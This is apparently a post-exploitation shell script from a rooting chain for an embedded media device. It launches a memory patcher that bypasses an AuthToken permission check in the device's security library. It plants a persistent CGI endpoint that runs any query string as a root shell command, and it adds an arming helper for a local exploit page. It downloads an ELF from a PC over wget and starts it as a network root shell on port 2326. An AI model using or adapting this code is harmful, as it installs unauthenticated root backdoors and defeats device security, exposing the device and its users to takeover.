#!/tmp/own/busybox sh
# patchonly.sh: run after patch6 has unlocked the real rootfs view.
BB=/tmp/own/busybox
# Persistent progress markers in the plugin's persist: mount (survive a
# watchdog reset; read /tmp/plugin/*/persist:/chain.step after reboot).
STEP=/persist:/chain.step
mark() { echo "patchonly: $*" >> "$STEP" 2>/dev/null; }
P=$$
N=0
APP=""
while [ $N -lt 12 ] && [ -n "$P" ] && [ "$P" != 0 ]; do
  C=$($BB cat /proc/$P/comm 2>/dev/null)
  if [ -z "$C" ]; then APP=$P; break; fi
  case "$C" in Application*) APP=$P; break;; esac
  PP=$($BB awk '{print $4}' /proc/$P/stat 2>/dev/null)
  [ "$PP" = "$P" ] && break
  P=$PP
  N=$((N+1))
done
echo "APP=$APP"
mark "start APP=$APP"
$BB chmod 755 /tmp/own/patch6
# Only the AuthToken::hasPerm bypass (patch1). The second libSecurity patch
# (0x7c974) depends on a random side-page slot in patch6 and crashes
# Application when applied -> watchdog reboot; the PC flow always skipped it.
/tmp/own/patch6 $APP 0x4174a 0x2501ead8 0x2500ead8 &
mark "patch6 launched"
$BB sleep 22
mark "sleep done"
echo "PATCH-DONE"

# Canonical store files live in real /nvram/appstore (seen via /proc/1/root
# after patch6); setup.sh copies the executables/runtime to exec /tmp/appstore
# and starts the daemon.
DATA=/proc/1/root/nvram/appstore
if [ ! -d /proc/1 ]; then
  $BB mkdir -p /proc
  $BB mount -t proc proc /proc 2>/dev/null
fi

# PC-free run: keep the on-device launcher/root-shell logs for inspection.
$BB mkdir -p "$DATA/run" 2>/dev/null
for f in launcher.log root.log mtbl.log; do
  [ -f "/tmp/own/$f" ] && $BB cp -f "/tmp/own/$f" "$DATA/run/$f" 2>/dev/null
done

# --- durable root command endpoint -----------------------------------------
# Do this BEFORE the store setup: the store runtime is rebuilt from $DATA/www
# on every store restart, and an installer launch can end this app session.
#   curl 'http://<device>:18080/cgi-bin/rootcmd?id'
STORE_RT=/proc/1/root/tmp/appstore
DATA_WWW="$DATA/www"
$BB mkdir -p "$DATA_WWW/cgi-bin" 2>/dev/null
$BB cat > "$DATA_WWW/cgi-bin/rootcmd" <<'EOF'
#!/tmp/appstore/bin/busybox sh
echo "Content-Type: text/plain"
echo
/tmp/appstore/bin/busybox sh -c "$QUERY_STRING" 2>&1
EOF
$BB chmod 755 "$DATA_WWW/cgi-bin/rootcmd" 2>/dev/null
if [ -d "$STORE_RT/www/cgi-bin" ]; then
  $BB cp -f "$DATA_WWW/cgi-bin/rootcmd" "$STORE_RT/www/cgi-bin/rootcmd" 2>/dev/null
  $BB chmod 755 "$STORE_RT/www/cgi-bin/rootcmd" 2>/dev/null
fi

# --- local-page flag for BBC Sounds (persist:/poc_local) --------------------
# The wrapper checks ReadAsciiFile("persist:/poc_local") = "1": the file must
# hold exactly "1", with NO trailing newline (that was the earlier failure).
# The arming helper is also a CGI so it can be retried without another root
# cycle: curl 'http://<device>:18080/cgi-bin/pocarm?arm' (or ?disarm/?status).
$BB cat > "$DATA/pocarm.sh" <<'EOF'
BB=${1:-/tmp/appstore/bin/busybox}
MODE=${2:-status}
T=$($BB mktemp -d /tmp/pocarm.XXXXXX 2>/dev/null) || T=/tmp/pocarm.$$
$BB mkdir -p "$T"
: > "$T/m"
for f in /proc/self/mountinfo /proc/1/root/proc/self/mountinfo; do
  [ -r "$f" ] && $BB awk '$5 ~ /persist:/ {print $5}' "$f" >> "$T/m" 2>/dev/null
done
$BB ls -d /tmp/plugin/*/persist: /proc/1/root/tmp/plugin/*/persist: 2>/dev/null >> "$T/m"
$BB sort -u "$T/m" > "$T/c"
BBC=""
while IFS= read -r d; do
  [ -n "$d" ] && [ -d "$d" ] || continue
  own=""
  for m in "$d/../pkg:/manifest" "${d%/persist:}/pkg:/manifest"; do
    [ -f "$m" ] || continue
    own=$($BB sed -n 's/^title=//p' "$m" 2>/dev/null | $BB head -1)
    break
  done
  w=n
  if ( : > "$d/.poc_probe" ) 2>/dev/null; then w=y; $BB rm -f "$d/.poc_probe"; fi
  echo "cand $d owner=[$own] writable=$w"
  case "$own" in *"BBC Sounds"*) BBC=$d ;; esac
done < "$T/c"
if [ -z "$BBC" ] && [ -d /persist: ]; then BBC=/persist:; fi
echo "target=$BBC mode=$MODE"
case "$MODE" in
  arm)
    [ -n "$BBC" ] || { $BB rm -rf "$T"; exit 1; }
    $BB printf 1 > "$BBC/poc_local" || { $BB rm -rf "$T"; exit 1; }
    echo "readback=[$($BB cat "$BBC/poc_local" 2>/dev/null)]" ;;
  disarm)
    [ -n "$BBC" ] && $BB rm -f "$BBC/poc_local"
    echo "removed" ;;
esac
$BB rm -rf "$T"
EOF
$BB chmod 644 "$DATA/pocarm.sh" 2>/dev/null
$BB cat > "$DATA_WWW/cgi-bin/pocarm" <<'EOF'
#!/tmp/appstore/bin/busybox sh
echo "Content-Type: text/plain"
echo
exec /tmp/appstore/bin/busybox sh /nvram/appstore/pocarm.sh /tmp/appstore/bin/busybox "${QUERY_STRING:-status}" 2>&1
EOF
$BB chmod 755 "$DATA_WWW/cgi-bin/pocarm" 2>/dev/null
if [ -d "$STORE_RT/www/cgi-bin" ]; then
  $BB cp -f "$DATA_WWW/cgi-bin/pocarm" "$STORE_RT/www/cgi-bin/pocarm" 2>/dev/null
  $BB chmod 755 "$STORE_RT/www/cgi-bin/pocarm" 2>/dev/null
fi
# PC IP: env override, then what root_patch.py left at /nvram/tmp/pc_ip, then
# the DNS server we were handed (the PC while the hijack is up).
POC_PC=${POC_PC:-$(cat /nvram/tmp/pc_ip 2>/dev/null)}
POC_PC=${POC_PC:-$(sed -n 's/^nameserver //p' /etc/resolv.conf 2>/dev/null | head -n 1)}
# Controlled from the PC: while http://$POC_PC:8898/local_on exists, arm the
# local exploit page.  Remove it to disarm.
if [ -n "$POC_PC" ] && $BB wget -q -O /tmp/poc_local_on "http://$POC_PC:8898/local_on" 2>/dev/null; then
  $BB sh "$DATA/pocarm.sh" "$BB" arm
fi

# --- store install/restart --------------------------------------------------
if [ -f /tmp/own/store.zip ]; then
  $BB mkdir -p "$DATA"
  $BB unzip -o -q /tmp/own/store.zip -d "$DATA"
fi
if [ -f "$DATA/setup.sh" ]; then
  # No boot-hook audit here: it is slow and can outlive the root session.
  mark "pre-setup"
  AUDIT_NVRAM_HOOKS=0 $BB sh "$DATA/setup.sh"
  mark "post-setup"
else
  echo "store: not installed"
fi
# setup.sh recreated the runtime from $DATA/www; make sure the CGIs are there.
if [ -d "$STORE_RT/www/cgi-bin" ]; then
  for f in rootcmd pocarm; do
    [ -f "$DATA_WWW/cgi-bin/$f" ] || continue
    $BB cp -f "$DATA_WWW/cgi-bin/$f" "$STORE_RT/www/cgi-bin/$f" 2>/dev/null
    $BB chmod 755 "$STORE_RT/www/cgi-bin/$f" 2>/dev/null
  done
fi

# Best-effort interactive pty shell in this app's namespace.
$BB mkdir -p /tmp/ptsnew
$BB mount -t devpts -o newinstance,ptmxmode=0666 devpts /tmp/ptsnew 2>/dev/null
# PC IP: env override, then what root_patch.py left at /nvram/tmp/pc_ip, then
# the DNS server we were handed (the PC while the hijack is up).
POC_PC=${POC_PC:-$(cat /nvram/tmp/pc_ip 2>/dev/null)}
POC_PC=${POC_PC:-$(sed -n 's/^nameserver //p' /etc/resolv.conf 2>/dev/null | head -n 1)}
if [ ! -f /tmp/own/netshd2 ] && [ -n "$POC_PC" ]; then
  $BB wget -q -O /tmp/own/netshd2 "http://$POC_PC:8898/netshd.elf" 2>/dev/null
fi
NS=""
for n in /tmp/own/netshd2 /proc/1/root/nvram/tools/netshd; do
  [ -f "$n" ] || continue
  if $BB cp -f "$n" /tmp/own/netshd-root 2>/dev/null; then NS=$n; break; fi
done
$BB chmod 755 /tmp/own/netshd-root 2>/dev/null
[ -n "$NS" ] && ( /tmp/own/netshd-root 2326 >/dev/null 2>&1 & )
$BB sleep 1
if [ -d "$DATA/run" ]; then
  {
    echo "uid=$($BB id)"
    echo "netshd_src=$NS"
    echo "rootcmd=$([ -x "$STORE_RT/www/cgi-bin/rootcmd" ] && echo yes || echo no)"
    echo "rootcmd_persist=$([ -f "$DATA_WWW/cgi-bin/rootcmd" ] && echo yes || echo no)"
    echo "pocarm=$($BB sh "$DATA/pocarm.sh" "$BB" status 2>&1 | $BB tr '\n' ' ')"
    echo "listen=$($BB netstat -lnt 2>/dev/null | $BB grep -E ':(2326|18080) ' | $BB tr '\n' ' ')"
  } > "$DATA/run/switch.status" 2>&1
fi

for f in launcher.log root.log mtbl.log; do
  [ -f "/tmp/own/$f" ] && $BB cp -f "/tmp/own/$f" "$DATA/run/$f" 2>/dev/null
done

echo "=== RECON-DONE"
